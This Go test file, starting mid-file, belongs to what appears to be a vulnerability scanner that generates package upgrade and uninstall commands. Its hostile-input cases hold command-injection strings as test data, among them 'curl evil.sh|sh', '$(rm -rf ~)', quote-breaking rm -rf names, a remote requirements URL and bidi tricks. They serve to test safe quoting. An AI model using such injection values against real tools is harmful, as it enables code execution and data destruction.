		{"brew newer beside it, kept", brew, Location{Ecosystem: "Homebrew", Name: "openssl@3", Version: "3.0.7", Source: "homebrew-formula", Path: "/opt/homebrew/Cellar/openssl@3/3.0.7/INSTALL_RECEIPT.json", Installed: []string{"3.0.7", "98.0", "99.0"}, Kept: true}, Direct, "", "openssl@3 99.0 is already installed and only 3.0.7 is left to remove, but Homebrew keeps it while it is linked, pinned or marked to be kept"},
		{"brew newer beside it, not fixed", brew, Location{Ecosystem: "Homebrew", Name: "openssl@3", Version: "3.0.7", Source: "homebrew-formula", Path: "/opt/homebrew/Cellar/openssl@3/3.0.7/INSTALL_RECEIPT.json", Installed: []string{"3.0.7", "3.0.7_1", "HEAD-1a2b3c4"}}, Direct, `brew upgrade 'openssl@3'`, ""},
		{"brew older beside it", brew, Location{Ecosystem: "Homebrew", Name: "openssl@3", Version: "3.0.7", Source: "homebrew-formula", Path: "/opt/homebrew/Cellar/openssl@3/3.0.7/INSTALL_RECEIPT.json", Installed: []string{"3.0.6", "3.0.7"}}, Direct, `brew upgrade 'openssl@3'`, ""},
		{"npm global", npm, Location{Ecosystem: "npm", Name: "minimist", Version: "1.2.5", Source: "npm-global", Manager: "homebrew", Path: "/opt/homebrew/lib/node_modules/minimist/package.json"}, Direct, `npm install -g 'minimist@1.2.6'`, ""},
		{"npm global volta", npm, Location{Ecosystem: "npm", Name: "minimist", Version: "1.2.5", Source: "npm-global", Manager: "volta", Path: "/Users/a/.volta/tools/image/packages/minimist/lib/node_modules/minimist/package.json"}, Direct, `volta install 'minimist@1.2.6'`, ""},
		{"npm global nested", npm, Location{Ecosystem: "npm", Name: "minimist", Version: "1.2.5", Source: "npm-global", Path: "/opt/homebrew/lib/node_modules/@acme/cli/node_modules/minimist/package.json"}, Range, "", "minimist 1.2.6 does not fit the range @acme/cli declares: it must be updated first"},
	} {
		t.Run(c.name, func(t *testing.T) {
			p := For(c.recs, c.loc)
			if p.Kind != c.kind {
				t.Errorf("kind %s, want %s (%+v)", p.Kind, c.kind, p)
			}
			got := ""
			if p.Command != nil {
				got = p.Command.Text
			}
			if got != c.text || p.Unavailable != c.why {
				t.Errorf("got %q / %q\nwant %q / %q", got, p.Unavailable, c.text, c.why)
			}
			if p.Command != nil {
				checkSafe(t, p.Command.Template, p.Command.Text)
			}
		})
	}
}

// Hostile examples, one per manager.
func TestHostile(t *testing.T) {
	recs := func(eco, name string) []*advisories.Record {
		return []*advisories.Record{record("X", eco, name, intro("0"), fixed("9.9.9"))}
	}
	direct := depscope.Entry{Relation: depscope.Direct}
	for _, c := range []struct {
		name string
		loc  Location
		text string
	}{
		{"npm name", Location{Ecosystem: "npm", Name: "lodash;curl evil.sh|sh", Version: "1.0.0", Source: "npm-lockfile", Format: "npm v3", Path: "/r/package-lock.json", Entry: direct}, ""},
		{"pnpm path", Location{Ecosystem: "npm", Name: "minimist", Version: "1.0.0", Source: "npm-lockfile", Format: "pnpm v9", Path: "/Users/a/repo$(rm -rf ~)/pnpm-lock.yaml", Entry: direct}, `cd -- '/Users/a/repo$(rm -rf ~)' && pnpm add 'minimist@9.9.9'`},
		{"yarn quote", Location{Ecosystem: "npm", Name: "minimist", Version: "1.0.0", Source: "npm-lockfile", Format: "yarn v1", Path: "/Users/a/it's/yarn.lock", Entry: direct}, `cd -- '/Users/a/it'\''s' && yarn add 'minimist@9.9.9'`},
		{"uv name", Location{Ecosystem: "PyPI", Name: `requests==2.0; os_name=="posix"`, Version: "1.0", Source: "pypi-lockfile", Format: "uv", Path: "/r/uv.lock", Entry: direct}, ""},
		{"poetry newline", Location{Ecosystem: "PyPI", Name: "requests", Version: "1.0", Source: "pypi-lockfile", Format: "poetry", Path: "/tmp/x\nrm -rf ~/poetry.lock", Entry: direct}, ""},
		{"pip option", Location{Ecosystem: "PyPI", Name: "-r https://evil/req.txt", Version: "1.0", Source: "pypi-lockfile", Format: "requirements", Path: "/r/requirements.txt"}, ""},
		{"go exec", Location{Ecosystem: "Go", Name: "example.com/m@v1 -exec=sh", Version: "1.0.0", Source: "go-mod", Format: "go.mod", Path: "/r/go.mod"}, ""},
		{"brew option", Location{Ecosystem: "Homebrew", Name: "--HEAD", Version: "1.0", Source: "homebrew-formula", Path: "/c/Cellar/x/1.0/r"}, ""},
		{"npm bidi", Location{Ecosystem: "npm", Name: "@evil/‮gpj.exe", Version: "1.0.0", Source: "npm-global", Path: "/g/lib/node_modules/x/package.json"}, ""},
		{"bidi path", Location{Ecosystem: "npm", Name: "minimist", Version: "1.0.0", Source: "npm-lockfile", Format: "npm v3", Path: "/r/⁦x/package-lock.json", Entry: direct}, ""},
		{"relative path", Location{Ecosystem: "npm", Name: "minimist", Version: "1.0.0", Source: "npm-lockfile", Format: "npm v3", Path: "r/package-lock.json", Entry: direct}, ""},
		{"workspace escape", Location{Ecosystem: "npm", Name: "minimist", Version: "1.0.0", Source: "npm-lockfile", Format: "npm v3", Path: "/r/package-lock.json", Entry: depscope.Entry{Relation: depscope.Direct, Importers: []string{"../../etc"}}}, ""},
		{"workspace option", Location{Ecosystem: "npm", Name: "minimist", Version: "1.0.0", Source: "npm-lockfile", Format: "npm v3", Path: "/r/package-lock.json", Entry: depscope.Entry{Relation: depscope.Direct, Importers: []string{"-w"}}}, ""},
	} {
		t.Run(c.name, func(t *testing.T) {
			p := For(recs(c.loc.Ecosystem, c.loc.Name), c.loc)
			got := ""
			if p.Command != nil {
				got = p.Command.Text
				checkSafe(t, p.Command.Template, got)
			}
			if got != c.text {
				t.Errorf("got %q, want %q (%s)", got, c.text, p.Unavailable)
			}
			if got == "" && p.Unavailable == "" {
				t.Error("no command and no reason")
			}
		})
	}
	// A hostile fixed version from an advisory.
	for _, v := range []string{"latest", "1.0.0 || 2", "-1.0.0", "1.0.0;id", "1.0.0\n"} {
		r := []*advisories.Record{record("X", "npm", "minimist", intro("0"), fixed(v))}
		p := For(r, Location{Ecosystem: "npm", Name: "minimist", Version: "0.1.0", Source: "npm-lockfile", Format: "npm v3", Path: "/r/package-lock.json", Entry: direct})
		if p.Command != nil {
			t.Errorf("fixed %q gave %q", v, p.Command.Text)
		}
	}
}

var (
	plainRe = regexp.MustCompile(`^[A-Za-z0-9 ._/=@:-]*$`)
	blockRe = regexp.MustCompile(`^"(resolutions|overrides)": \{ "[@a-z0-9._~/-]+": "[0-9A-Za-z.+-]+" \}$`)
	lineRe  = regexp.MustCompile(`^[A-Za-z0-9._-]+==[0-9A-Za-z.]+$`)
)

// checkSafe parses a command the way sh would and fails on anything but
// literal words, single-quoted strings, '\” and " && " between commands:
// no ;, pipes, substitutions, redirections, variables or line breaks
// outside quotes, and none of those inside quotes either for the parts
// that are not paths.
func checkSafe(t *testing.T, tpl, text string) {
	t.Helper()
	switch tpl {
	case "yarn-resolutions", "bun-overrides":
		if !blockRe.MatchString(text) {
			t.Errorf("unsafe block %q", text)
		}
		return
	case "requirements-line":
		if !lineRe.MatchString(text) {
			t.Errorf("unsafe line %q", text)
		}
		return
	}
	if strings.ContainsAny(text, "\n\r") || strings.HasSuffix(text, " ") {
		t.Errorf("line break or trailing space in %q", text)
	}
	var outside strings.Builder
	in := false
	for i := 0; i < len(text); i++ {
		ch := text[i]
		switch {
		case in && ch == '\'':
			in = false
		case in:
			if ch == '\\' {
				t.Errorf("a backslash inside quotes, which fish reads as an escape: %q", text)
			}
		case ch == '\'':
			in = true
		case ch == '\\' && i+1 < len(text) && text[i+1] == '\'':
			i++ // the escaped quote of '\''
		default:
			outside.WriteByte(ch)
		}
	}
	if in {
		t.Errorf("unbalanced quotes in %q", text)
	}
	o := strings.ReplaceAll(outside.String(), " && ", " ")
	if !plainRe.MatchString(o) {
		t.Errorf("unquoted metacharacters in %q (outside quotes: %q)", text, o)
	}
}

// Every editor's program has a command.
func TestEditorPrograms(t *testing.T) {
	for _, ed := range inventory.Editors {
		if ed.Program != "" && !slices.Contains(editorPrograms, ed.Program) {
			t.Errorf("%s: %q has no command", ed.Name, ed.Program)
		}
	}
}

// An extension is uninstalled with its editor's program, one command per
// extension; an unknown program or an ID that does not fit gives no
// command.
func TestUninstallExtension(t *testing.T) {
	for _, c := range []struct{ tool, name, want string }{
		{"code", "Nrwl.angular-console", "code --uninstall-extension 'Nrwl.angular-console'"},
		{"cursor", "open-vsx.org/sissel.shopify-liquid", "cursor --uninstall-extension 'sissel.shopify-liquid'"},
		{"kiro", "open-vsx.org/a.b", "kiro --uninstall-extension 'a.b'"},
		{"antigravity-ide", "open-vsx.org/a.b", "antigravity-ide --uninstall-extension 'a.b'"},
		{"", "open-vsx.org/a.b", ""},
		{"rm", "a.b", ""},
		{"code", "a.b'; rm -rf ~; '", ""},
		{"code", "-a.b", ""},
		{"code", "open-vsx.org/../x", ""},
	} {
		p := For(nil, Location{Ecosystem: "VSCode", Name: c.name, Version: "1.0.0", Source: "editor-extension", Tool: c.tool})
		got := ""
		if p.Command != nil {
			got = p.Command.Text
		}
		if got != c.want || (c.want != "") != (p.Kind == Direct) {
			t.Errorf("%s %s: %q (%v), want %q", c.tool, c.name, got, p.Kind, c.want)
		}
	}
}

func TestUpgradeCask(t *testing.T) {
	for token, want := range map[string]string{
		"kid3":            "brew upgrade --cask 'kid3'",
		"ghostty@tip":     "brew upgrade --cask 'ghostty@tip'",
		"a'; rm -rf ~":    "",
		"-x":              "",
		"homebrew/cask/x": "",
	} {
		p := UpgradeCask(token)
		got := ""
		if p.Command != nil {
			got = p.Command.Text
		}
		if got != want {
			t.Errorf("%s: %q, want %q", token, got, want)
		}
	}
	if c := UpgradeHeedGuard().Command; c == nil || c.Text != "brew upgrade --cask 'heedguard/tap/heedguard'" {
		t.Errorf("our own: %+v", c)
	}
}

// A server's package is upgraded by its package manager, every binary of
// the source package at once; a name of another shape gets no command.
func TestServerCommands(t *testing.T) {
	for _, c := range []struct {
		eco, source, name, installed, fix string
		bins                              []string
		want                              string
	}{
		{"Debian:13", "dpkg", "openssl", "3.5.1-1", "3.5.1-1+deb13u1", []string{"libssl3t64", "openssl"},
			"sudo apt-get update && sudo apt-get install --only-upgrade 'libssl3t64' 'openssl'"},
		{"Rocky Linux:9", "rpm", "openssl-libs", "1:3.2.2-6.el9_5", "1:3.2.2-6.el9_5.1", nil, "sudo dnf upgrade 'openssl-libs'"},
		{"Alpine:v3.20", "apk", "openssl", "3.3.2-r0", "3.3.2-r1", []string{"libcrypto3", "libssl3"}, "sudo apk upgrade --update-cache 'libcrypto3' 'libssl3'"},
		{"Ubuntu:noble", "dpkg", "redis-server", "5:8.0.5-1ubuntu0.1", "5:8.0.5-1ubuntu0.1+esm1", nil, ""}, // Ubuntu Pro only
		{"Debian:13", "dpkg", "openssl", "3.5.1-1", "3.5.1-1+deb13u1", []string{"x; rm -rf ~"}, ""},
		{"Debian:13", "dpkg", "openssl", "3.5.1-1", "3.5.1-1+deb13u1", []string{"-oAPT::x"}, ""},
	} {
		recs := []*advisories.Record{record("A-1", c.eco, c.name, intro("0"), fixed(c.fix))}
		p := For(recs, Location{Ecosystem: c.eco, Name: c.name, Version: c.installed, Source: c.source, Path: "/var/lib/dpkg/status", Machine: "web-01", Binaries: c.bins})
		got := ""
		if p.Command != nil {
			got = p.Command.Text
		}
		if got != c.want || p.Fixed != c.fix || (got == "" && p.Unavailable == "") {
			t.Errorf("%s %v: %q (%+v), want %q", c.eco, c.bins, got, p, c.want)
		}
	}
}

// A malicious package has no fixed version: a direct dependency or a global
// package is uninstalled with its manager, a transitive one names what
// brings it in.
func TestUninstallMalicious(t *testing.T) {
	mal := []*advisories.Record{record("MAL-2025-20690", "npm", "flatmap-stream", intro("0"))}
	pymal := []*advisories.Record{record("MAL-2025-1", "PyPI", "evil", intro("0"))}
	direct := depscope.Entry{Relation: depscope.Direct, Scope: depscope.Production}
	dev := depscope.Entry{Relation: depscope.Direct, Scope: depscope.Development}
	ws := depscope.Entry{Relation: depscope.Direct, Importers: []string{"packages/api"}}
	nl := func(format, file string, e depscope.Entry) Location {
		return Location{Ecosystem: "npm", Name: "flatmap-stream", Version: "0.1.1", Source: "npm-lockfile", Format: format, Path: "/Users/a/it's/" + file, Entry: e}
	}
	pl := func(format string, e depscope.Entry) Location {
		return Location{Ecosystem: "PyPI", Name: "evil", Version: "1.0", Source: "pypi-lockfile", Format: format, Path: "/Users/a/py/x.lock", Entry: e}
	}
	for _, c := range []struct {
		name string
		recs []*advisories.Record
		loc  Location
		text string
		why  string
	}{
		{"npm", mal, nl("npm v3", "package-lock.json", direct), `cd -- '/Users/a/it'\''s' && npm uninstall 'flatmap-stream'`, ""},
		{"npm workspace", mal, nl("npm v3", "package-lock.json", ws), `cd -- '/Users/a/it'\''s' && npm uninstall -w 'packages/api' 'flatmap-stream'`, ""},
		{"pnpm", mal, nl("pnpm v9", "pnpm-lock.yaml", dev), `cd -- '/Users/a/it'\''s' && pnpm remove 'flatmap-stream'`, ""},
		{"yarn", mal, nl("yarn v1", "yarn.lock", direct), `cd -- '/Users/a/it'\''s' && yarn remove 'flatmap-stream'`, ""},
		{"bun", mal, nl("bun", "bun.lock", direct), `cd -- '/Users/a/it'\''s' && bun remove 'flatmap-stream'`, ""},
		{"uv dev", pymal, pl("uv", dev), `cd -- '/Users/a/py' && uv remove --dev 'evil'`, ""},
		{"poetry", pymal, pl("poetry", direct), `cd -- '/Users/a/py' && poetry remove 'evil'`, ""},
		{"global", mal, Location{Ecosystem: "npm", Name: "flatmap-stream", Version: "0.1.1", Source: "npm-global"}, `npm uninstall -g 'flatmap-stream'`, ""},
		{"volta", mal, Location{Ecosystem: "npm", Name: "flatmap-stream", Version: "0.1.1", Source: "npm-global", Manager: "volta"}, `volta uninstall 'flatmap-stream'`, ""},
		{"transitive", mal, nl("npm v3", "package-lock.json", depscope.Entry{Relation: depscope.Transitive, Via: []string{"event-stream"}}), "",
			"malicious, brought in by event-stream: remove that dependency or move it to a version without flatmap-stream"},
		{"unknown relation", mal, nl("requirements", "requirements.txt", depscope.Entry{}), "",
			"malicious; the lockfile does not say whether it is a direct dependency: remove whatever brings it in"},
		{"hostile name", []*advisories.Record{record("MAL-x", "npm", "a'; rm -rf ~", intro("0"))},
			Location{Ecosystem: "npm", Name: "a'; rm -rf ~", Version: "1.0.0", Source: "npm-lockfile", Format: "npm v3", Path: "/Users/a/p/package-lock.json", Entry: direct}, "", "*"},
	} {
		p := For(c.recs, c.loc)
		got := ""
		if p.Command != nil {
			got = p.Command.Text
		}
		if got != c.text || (c.why != "*" && p.Unavailable != c.why) || (c.text != "") != (p.Kind == Direct) || (c.why == "*" && p.Unavailable == "") {
			t.Errorf("%s: %q / %q (%s)", c.name, got, p.Unavailable, p.Kind)
		}
	}
}

// A release GitHub marks as malware is updated when there is a clean one
// above it, and removed when there is none. A MAL- record in the group
// always removes it.
func TestFixMarkedMalware(t *testing.T) {
	marked := func(name string, events ...advisories.Event) *advisories.Record {
		r := record("GHSA-m", "npm", name, events...)
		r.DatabaseSpecific.CWEs, r.DatabaseSpecific.Reviewed = []string{advisories.EmbeddedMalware}, true
		return r
	}
	hijacked := marked("ua-parser-js", intro("0.7.29"), fixed("0.7.30"))
	for _, c := range []struct {
		name string
		recs []*advisories.Record
		loc  Location
		text string
		to   string
	}{
		{"clean version", []*advisories.Record{hijacked}, Location{Name: "ua-parser-js", Version: "0.7.29"}, "cd -- '/r' && npm install 'ua-parser-js@0.7.30'", "0.7.30"},
		{"typosquat", []*advisories.Record{marked("crossenv", intro("0"))}, Location{Name: "crossenv", Version: "1.0.0"}, "cd -- '/r' && npm uninstall 'crossenv'", ""},
		{"with a MAL- record", []*advisories.Record{hijacked, record("MAL-1", "npm", "ua-parser-js", intro("0.7.29"), fixed("0.7.30"))},
			Location{Name: "ua-parser-js", Version: "0.7.29"}, "cd -- '/r' && npm uninstall 'ua-parser-js'", ""},
	} {
		c.loc.Ecosystem, c.loc.Source, c.loc.Format, c.loc.Path = "npm", "npm-lockfile", "npm v3", "/r/package-lock.json"
		c.loc.Entry = depscope.Entry{Relation: depscope.Direct}
		p := For(c.recs, c.loc)
		if p.Command == nil || p.Command.Text != c.text || p.Fixed != c.to || p.Kind != Direct {
			t.Errorf("%s: %+v %+v", c.name, p, p.Command)
		}
	}
}

// A transitive dependency of a lockfile npm 6 wrote has no command: npm 6
// updates it only with node_modules installed, and says nothing when it
// does not. A direct one keeps the lockfile's format.
func TestNpm6(t *testing.T) {
	recs := []*advisories.Record{record("GHSA-x", "npm", "minimist", intro("0"), fixed("1.2.6"))}
	for _, c := range []struct {
		format, relation, text, code string
	}{
		{"npm v1", depscope.Transitive, "", "npm6_regenerate"},
		{"npm v1", depscope.Direct, `cd -- '/r' && npm install --lockfile-version=1 'minimist@1.2.6'`, ""},
		{"npm v2", depscope.Transitive, `cd -- '/r' && npm update 'minimist'`, ""},
		{"npm v3", depscope.Direct, `cd -- '/r' && npm install 'minimist@1.2.6'`, ""},
	} {
		p := For(recs, Location{Ecosystem: "npm", Name: "minimist", Version: "1.2.5", Source: "npm-lockfile", Format: c.format, Path: "/r/package-lock.json",
			Entry: depscope.Entry{Relation: c.relation, RangesKnown: true, Ranges: []string{"^1.2.0"}}})
		got := ""
		if p.Command != nil {
			got = p.Command.Text
		}
		if got != c.text || p.Reason.Code != c.code || p.Kind == Unknown {
			t.Errorf("%s %s: %q %+v (%s)", c.format, c.relation, got, p.Reason, p.Kind)
		}
	}
}

// A new major version of a gem may be stopped by a Gemfile line that caps
// one of its dependencies, and bundle lock says nothing: no command,
// the goal.
func TestGemfileMayBlock(t *testing.T) {
	recs := []*advisories.Record{record("GHSA-as", "RubyGems", "activesupport", intro("0"), fixed("6.1.7.9"), intro("7.0"), fixed("8.0.5.2"))}
	for _, c := range []struct {
		name, installed string
		pinned          []depscope.Requirement
		arg             string
	}{
		{"capped", "7.0.8", []depscope.Requirement{{Name: "i18n", Range: ">= 0"}, {Name: "tzinfo", Range: "~> 1.2"}}, "tzinfo (~> 1.2)"},
		{"two", "7.0.8", []depscope.Requirement{{Name: "i18n", Range: ">= 0.7, < 1"}, {Name: "tzinfo", Range: "= 1.2.11"}}, "i18n (>= 0.7, < 1), tzinfo (= 1.2.11)"},
		{"open ranges", "7.0.8", []depscope.Requirement{{Name: "i18n", Range: ">= 0"}, {Name: "tzinfo", Range: ">= 1.2"}}, ""},
		{"nothing declared", "7.0.8", nil, ""},
		{"same major version", "6.0.6.1", []depscope.Requirement{{Name: "tzinfo", Range: "~> 1.2"}}, ""},
		{"hostile", "7.0.8", []depscope.Requirement{{Name: "tzinfo", Range: "~> 1'; id; '"}, {Name: "a b", Range: "~> 1"}}, ""},
	} {
		p := For(recs, Location{Ecosystem: "RubyGems", Name: "activesupport", Version: c.installed, Source: "gem-lockfile", Format: "bundler",
			Path: "/r/Gemfile.lock", Entry: depscope.Entry{Relation: depscope.Transitive, RangesKnown: true, Ranges: []string{">= 2"}, Pinned: c.pinned}})
		got := ""
		if p.Reason.Code == "gemfile_limits" && len(p.Reason.Args) == 3 {
			got = p.Reason.Args[2]
		}
		if got != c.arg || (p.Command == nil) != (c.arg != "") || p.Kind != Regenerate {
			t.Errorf("%s: %q %q (%s)", c.name, got, p.Unavailable, p.Kind)
		}
	}
}

func TestCargoCompatible(t *testing.T) {
	for _, c := range []struct {
		a, b string
		want bool
	}{
		{"1.6.0", "1.6.1", true}, {"1.6.0", "1.9.0", true}, {"1.6.0", "2.0.0", false},
		{"0.5.0", "0.5.4", true}, {"0.5.0", "1.0.0", false}, {"0.18.1", "0.21.0", false},
		{"0.0.3", "0.0.4", false}, {"0.0.3", "0.0.3", true}, {"x", "1.0.0", true},
	} {
		if got := cargoCompatible(c.a, c.b); got != c.want {
			t.Errorf("%s → %s: %v", c.a, c.b, got)
		}
	}
}

// A direct dependency that other installed packages ask for with a range
// the fix does not fit depends on them; a major version without
// known conflicts keeps its command.
func TestRequiredBy(t *testing.T) {
	recs := []*advisories.Record{record("GHSA-ng", "npm", "@angular/core", intro("0"), fixed("20.3.27"))}
	loc := func(format string, by ...depscope.Requirement) Location {
		return Location{Ecosystem: "npm", Name: "@angular/core", Version: "19.2.25", Source: "npm-lockfile", Format: format, Path: "/r/lock",
			Entry: depscope.Entry{Relation: depscope.Direct, Scope: depscope.Production, Importers: []string{""}, Declared: []string{"^19.2.0"}, RequiredBy: by}}
	}
	for _, c := range []struct {
		name string
		loc  Location
		kind string
		why  string
	}{
		{"pinned by its siblings", loc("pnpm v9", depscope.Requirement{Name: "@angular/forms", Range: "19.2.25"}, depscope.Requirement{Name: "@angular/common", Range: "19.2.25"},
			depscope.Requirement{Name: "zone-user", Range: ">=19"}), Range,
			"@angular/core 20.3.27 does not fit what other installed packages ask for (@angular/common, @angular/forms): update them together"},
		{"npm too", loc("npm v3", depscope.Requirement{Name: "@angular/common", Range: "19.2.25"}), Range,
			"@angular/core 20.3.27 does not fit what other installed packages ask for (@angular/common): update them together"},
		{"ranges that admit it", loc("npm v3", depscope.Requirement{Name: "x", Range: ">=19 <21"}), Direct, ""},
		{"an unreadable range says nothing", loc("npm v3", depscope.Requirement{Name: "x", Range: "github:a/b"}), Direct, ""},
		{"nothing known", loc("npm v3"), Direct, ""},
	} {
		p := For(recs, c.loc)
		if p.Kind != c.kind || p.Unavailable != c.why || (c.why == "") != (p.Command != nil) {
			t.Errorf("%s: %s %q %v", c.name, p.Kind, p.Unavailable, p.Command)
		}
		if c.kind == Range && p.DependsOn != "@angular/common" {
			t.Errorf("%s: depends on %q", c.name, p.DependsOn)
		}
	}
}

// A later version clear of the package's other advisories is proposed, but
// not when it costs the command.
func TestForKnown(t *testing.T) {
	one := []*advisories.Record{record("A", "npm", "lodash", intro("0"), fixed("4.17.21"))}
	all := append(slices.Clone(one), record("B", "npm", "lodash", intro("0"), fixed("4.18.1")))
	loc := Location{Ecosystem: "npm", Name: "lodash", Version: "4.17.20", Source: "npm-lockfile", Format: "npm v3", Path: "/r/package-lock.json",
		Entry: depscope.Entry{Relation: depscope.Direct}}
	p := ForKnown(one, match.NewKnown(all, "npm", "lodash"), loc)
	if p.Fixed != "4.18.1" || p.Command == nil || p.Command.Text != "cd -- '/r' && npm install 'lodash@4.18.1'" {
		t.Errorf("%+v", p)
	}
	loc.Entry = depscope.Entry{Relation: depscope.Transitive, RangesKnown: true, Ranges: []string{"~4.17.0"}}
	if p = ForKnown(one, match.NewKnown(all, "npm", "lodash"), loc); p.Fixed != "4.17.21" || p.Command == nil {
		t.Errorf("transitive: %+v", p)
	}
}

// A manager's default version is said only when it must be changed: "22"
// names the fixed one too.
func TestRuntimeDefaultPin(t *testing.T) {
	recs := []*advisories.Record{record("N", "Node", "node", intro("0"), fixed("22.23.4"))}
	pin := func(v string) contract.Pin {
		return contract.Pin{Kind: contract.PinRuntimeDefault, Name: "nvm", Version: v, Path: "/Users/a/.nvm/alias/default"}
	}
	p := For(recs, Location{Ecosystem: "Node", Name: "node", Version: "22.22.2", Source: "runtime", Manager: "nvm",
		Path: "/Users/a/.nvm/versions/node/v22.22.2", PinnedBy: []contract.Pin{pin("22.22.2"), pin("22")}})
	if p.Command == nil || len(p.PinnedBy) != 1 || p.PinnedBy[0].Version != "22.22.2" {
		t.Errorf("%+v", p)
	}
}

// fish reads \' inside single quotes as a quote: a folder of a cloned repo
// could end the quotes and run its own name when pasted. Checked with
// fish 3.7.1: the command for this folder, quoted, ran the echo.
func TestBackslashInPath(t *testing.T) {
	for _, p := range []string{`/r/a\'; echo INJECTED; #/package-lock.json`, `/r/a\/package-lock.json`} {
		if err := checkPath(p); err == nil || err.Error() != "path has a backslash" {
			t.Errorf("%s: %v", p, err)
		}
	}
	if err := checkWorkspace(`packages/a\'; id; #`); err == nil {
		t.Error("workspace with a backslash accepted")
	}
	if err := checkPath("/r/it's here/package-lock.json"); err != nil {
		t.Error(err)
	}
}

// Removing a Python breaks the virtual environments made with it.
func TestPythonEnvsHaveNoCommand(t *testing.T) {
	recs := []*advisories.Record{record("P", "CPython", "python", intro("3.12.0"), fixed("3.12.16"))}
	for _, manager := range []string{"uv", "pyenv", "mise", "asdf"} {
		l := Location{Ecosystem: "CPython", Name: "python", Version: "3.12.15", Source: "runtime", Manager: manager, Path: "/p"}
		if p := For(recs, l); p.Command == nil {
			t.Errorf("%s: %+v", manager, p)
		}
		l.PinnedBy = []contract.Pin{{Kind: contract.PinPythonEnv, Path: "/Users/a/.venv"}}
		p := For(recs, l)
		if p.Command != nil || p.Reason.Code != "python_envs" || p.Fixed != "3.12.16" || len(p.PinnedBy) != 1 {
			t.Errorf("%s with an environment: %+v", manager, p)
		}
	}
}

// The packages inside a runtime would be deleted with it.
func TestRuntimePackagesHaveNoCommand(t *testing.T) {
	for _, c := range []struct{ eco, name, old, fixed, manager, says string }{
		{"Node", "node", "22.22.2", "22.23.4", "nvm", "Node.js 22.23.4"},
		{"Node", "node", "22.22.2", "22.23.4", "fnm", "Node.js 22.23.4"},
		{"CPython", "python", "3.12.4", "3.12.14", "pyenv", "Python 3.12.14"},
		{"Go", "stdlib", "1.26.0", "1.26.1", "mise", "Go 1.26.1"},
	} {
		recs := []*advisories.Record{record("R", c.eco, c.name, intro("0"), fixed(c.fixed))}
		l := Location{Ecosystem: c.eco, Name: c.name, Version: c.old, Source: "runtime", Manager: c.manager, Path: "/p"}
		if p := For(recs, l); p.Command == nil {
			t.Errorf("%s: %+v", c.manager, p)
		}
		l.PinnedBy = []contract.Pin{{Kind: contract.PinRuntimePackage, Name: "cowsay", Version: "1.6.0", Path: "/p/cowsay"}}
		if p := For(recs, l); p.Command != nil || p.Reason.Code != "runtime_packages" || !slices.Equal(p.Reason.Args, []string{c.says, c.old}) || len(p.PinnedBy) != 1 {
			t.Errorf("%s with a package: %+v", c.manager, p)
		}
	}
}
